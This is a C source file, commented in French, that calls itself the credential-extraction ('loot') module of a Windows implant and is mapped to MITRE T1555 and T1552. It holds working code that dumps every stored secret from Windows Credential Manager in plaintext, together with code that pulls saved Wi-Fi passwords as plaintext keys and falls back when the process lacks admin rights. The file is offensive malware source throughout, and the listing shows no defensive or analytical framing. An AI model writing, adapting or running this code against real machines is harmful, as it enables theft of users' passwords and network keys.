/*
 * loot.c — Module d'extraction de credentials (MITRE T1555, T1552)
 *
 * Extrait les credentials stockés sur la cible Windows :
 *   - Windows Credential Manager via CredEnumerateA (T1555.004)
 *   - Mots de passe Wi-Fi via l'API Wlan (T1552)
 *
 * Tout en Win32 pur, pas de cmd.exe ni PowerShell.
 * Variantes ANSI (A) utilisées partout, comme le reste de l'implant.
 */

#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>

#include <windows.h>

#include <wincred.h>
#include <wlanapi.h>

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "loot.h"

#ifndef WLAN_PROFILE_GET_PLAINTEXT_KEY
#define WLAN_PROFILE_GET_PLAINTEXT_KEY 0x00000004
#endif

/* ------------------------------------------------------------------ */
/* Tampon de sortie borné (64 Ko max)                                 */
/* ------------------------------------------------------------------ */

typedef struct {
    char data[LOOT_BUFFER_SIZE];
    size_t len;
} loot_buf;

static void lb_init(loot_buf *lb) {
    lb->len = 0;
    lb->data[0] = '\0';
}

static void lb_append(loot_buf *lb, const char *fmt, ...) {
    va_list ap;
    int written;
    size_t space;

    if (lb->len >= LOOT_BUFFER_SIZE - 1)
        return;
    space = LOOT_BUFFER_SIZE - 1 - lb->len;
    va_start(ap, fmt);
    written = vsnprintf(lb->data + lb->len, space, fmt, ap);
    va_end(ap);
    if (written < 0)
        return;
    if ((size_t)written > space)
        written = (int)space;
    lb->len += (size_t)written;
    lb->data[lb->len] = '\0';
}

static char *lb_dup(loot_buf *lb) {
    char *out = malloc(lb->len + 1);

    if (out == NULL)
        return NULL;
    memcpy(out, lb->data, lb->len + 1);
    return out;
}

/* ------------------------------------------------------------------ */
/* Helpers                                                            */
/* ------------------------------------------------------------------ */

static const char *cred_type_str(DWORD type) {
    switch (type) {
    case CRED_TYPE_GENERIC:
        return "GENERIC";
    case CRED_TYPE_DOMAIN_PASSWORD:
        return "DOMAIN";
    case CRED_TYPE_DOMAIN_CERTIFICATE:
        return "CERT";
    case CRED_TYPE_DOMAIN_VISIBLE_PASSWORD:
        return "VISIBLE";
    default:
        return "OTHER";
    }
}

/* Extraction basique d'une valeur entre <tag> et </tag> dans du XML ANSI.
 * Suffisant pour le XML bien structuré des profils Wi-Fi Windows. */
static void xml_extract(const char *xml, const char *tag, char *out, size_t out_len) {
    char open_tag[64];
    char close_tag[64];
    const char *start;
    const char *end;
    size_t len;

    snprintf(open_tag, sizeof(open_tag), "<%s>", tag);
    snprintf(close_tag, sizeof(close_tag), "</%s>", tag);
    start = strstr(xml, open_tag);
    if (start == NULL) {
        out[0] = '\0';
        return;
    }
    start += strlen(open_tag);
    end = strstr(start, close_tag);
    if (end == NULL) {
        out[0] = '\0';
        return;
    }
    len = (size_t)(end - start);
    if (len >= out_len)
        len = out_len - 1;
    memcpy(out, start, len);
    out[len] = '\0';
}

/* ------------------------------------------------------------------ */
/* Windows Credential Manager — T1555.004                             */
/* ------------------------------------------------------------------ */

char *loot_credentials(void) {
    PCREDENTIALA *creds = NULL;
    DWORD count = 0;
    DWORD i;
    loot_buf lb;

    lb_init(&lb);
    lb_append(&lb, "[loot] Windows Credential Manager — MITRE T1555.004\n\n");

    if (!CredEnumerateA(NULL, 0, &count, &creds)) {
        DWORD err = GetLastError();
        if (err == ERROR_NOT_FOUND)
            lb_append(&lb, "  (aucun credential stocke)\n");
        else
            lb_append(&lb, "  error — CredEnumerate failed (error %lu)\n", err);
        return lb_dup(&lb);
    }

    lb_append(&lb, "  %lu credential(s) trouves\n\n", count);

    for (i = 0; i < count; i++) {
        PCREDENTIALA c = creds[i];

        lb_append(&lb, "--- [%lu] %s ---\n", i + 1, cred_type_str(c->Type));
        lb_append(&lb, "  target: %s\n", c->TargetName ? c->TargetName : "(null)");
        if (c->UserName != NULL)
            lb_append(&lb, "  user:   %s\n", c->UserName);
        if ((c->Type == CRED_TYPE_GENERIC ||
             c->Type == CRED_TYPE_DOMAIN_VISIBLE_PASSWORD) &&
            c->CredentialBlobSize > 0 && c->CredentialBlob != NULL) {
            lb_append(&lb, "  secret: %.*s\n",
                      (int)c->CredentialBlobSize, (char *)c->CredentialBlob);
        }
        lb_append(&lb, "\n");
    }

    CredFree(creds);
    return lb_dup(&lb);
}

/* ------------------------------------------------------------------ */
/* Wi-Fi saved passwords — T1552                                      */
/* ------------------------------------------------------------------ */

char *loot_wifi(void) {
    HANDLE wlan = NULL;
    DWORD negotiated = 0;
    DWORD result;
    PWLAN_INTERFACE_INFO_LIST ifaces = NULL;
    loot_buf lb;
    DWORD iface_idx;

    lb_init(&lb);
    lb_append(&lb, "[loot] Wi-Fi saved passwords — MITRE T1552\n\n");

    result = WlanOpenHandle(2, NULL, &negotiated, &wlan);
    if (result != ERROR_SUCCESS) {
        lb_append(&lb, "  error — WlanOpenHandle failed (error %lu)\n", result);
        return lb_dup(&lb);
    }

    result = WlanEnumInterfaces(wlan, NULL, &ifaces);
    if (result != ERROR_SUCCESS || ifaces == NULL) {
        lb_append(&lb, "  error — WlanEnumInterfaces failed (error %lu)\n", result);
        WlanCloseHandle(wlan, NULL);
        return lb_dup(&lb);
    }

    if (ifaces->dwNumberOfItems == 0) {
        lb_append(&lb, "  (aucune interface Wi-Fi detectee)\n");
        WlanFreeMemory(ifaces);
        WlanCloseHandle(wlan, NULL);
        return lb_dup(&lb);
    }

    for (iface_idx = 0; iface_idx < ifaces->dwNumberOfItems; iface_idx++) {
        GUID *guid = &ifaces->InterfaceInfo[iface_idx].InterfaceGuid;
        PWLAN_PROFILE_INFO_LIST profiles = NULL;
        DWORD prof_idx;

        result = WlanGetProfileList(wlan, guid, NULL, &profiles);
        if (result != ERROR_SUCCESS || profiles == NULL)
            continue;

        for (prof_idx = 0; prof_idx < profiles->dwNumberOfItems; prof_idx++) {
            LPWSTR xml_w = NULL;
            DWORD flags = WLAN_PROFILE_GET_PLAINTEXT_KEY;
            DWORD access = 0;
            char xml_a[8192];
            char ssid[256];
            char auth[64];
            char key[256];
            int conv;

            result = WlanGetProfile(wlan, guid, profiles->ProfileInfo[prof_idx].strProfileName,
                                    NULL, &xml_w, &flags, &access);
            if (result != ERROR_SUCCESS || xml_w == NULL) {
                /* Pas admin → le flag plaintext key est refuse.
                 * On retente sans pour au moins lister les reseaux. */
                flags = 0;
                result = WlanGetProfile(wlan, guid, profiles->ProfileInfo[prof_idx].strProfileName,
                                        NULL, &xml_w, &flags, &access);
                if (result != ERROR_SUCCESS || xml_w == NULL)
                    continue;
            }

            conv = WideCharToMultiByte(CP_ACP, 0, xml_w, -1, xml_a,
                                       (int)sizeof(xml_a), NULL, NULL);
            WlanFreeMemory(xml_w);
            if (conv <= 0)
                continue;

            xml_extract(xml_a, "name", ssid, sizeof(ssid));
            xml_extract(xml_a, "authentication", auth, sizeof(auth));
            xml_extract(xml_a, "keyMaterial", key, sizeof(key));

            lb_append(&lb, "--- %s ---\n", ssid[0] ? ssid : "(inconnu)");
            lb_append(&lb, "  auth: %s\n", auth[0] ? auth : "open");
            if (key[0] != '\0')
                lb_append(&lb, "  key:  %s\n", key);
            else
                lb_append(&lb, "  key:  (non disponible — besoin admin)\n");
            lb_append(&lb, "\n");
        }

        WlanFreeMemory(profiles);
    }

    WlanFreeMemory(ifaces);
    WlanCloseHandle(wlan, NULL);
    return lb_dup(&lb);
}
